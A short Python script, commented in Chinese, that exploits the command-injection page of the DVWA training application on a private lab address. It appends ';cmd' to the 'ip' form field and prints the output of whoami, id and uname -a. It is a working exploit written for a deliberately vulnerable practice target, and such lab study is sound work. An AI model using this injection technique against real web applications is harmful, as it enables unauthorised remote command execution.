import requests
from bs4 import BeautifulSoup

# ===== 配置区 =====
TARGET_URL = "http://192.168.73.135/DVWA/vulnerabilities/exec/"
COOKIES = {"PHPSESSID": "5hec33rjdbbjh4d6pbm10imae5", "security": "low"}


def exploit(cmd):
    payload = f"127.0.0.1;{cmd}"
    data = {"ip": payload, "Submit": "Submit"}

    resp = requests.post(TARGET_URL, data=data, cookies=COOKIES)

    # 从响应里提取<pre> 标签内容
    soup = BeautifulSoup(resp.text,"html.parser")
    pre = soup.find("pre")
    if pre:
        print(f"[+] 命令'{cmd}' 执行结果：\n{pre.text.strip()}\n")
    else:
        print("[-] 未找到回显，检查 Cookie 或 URL")


if __name__ == "__main__":
    # 想执行什么命令就传什么
    exploit("whoami")
    exploit("id")
    exploit("uname -a")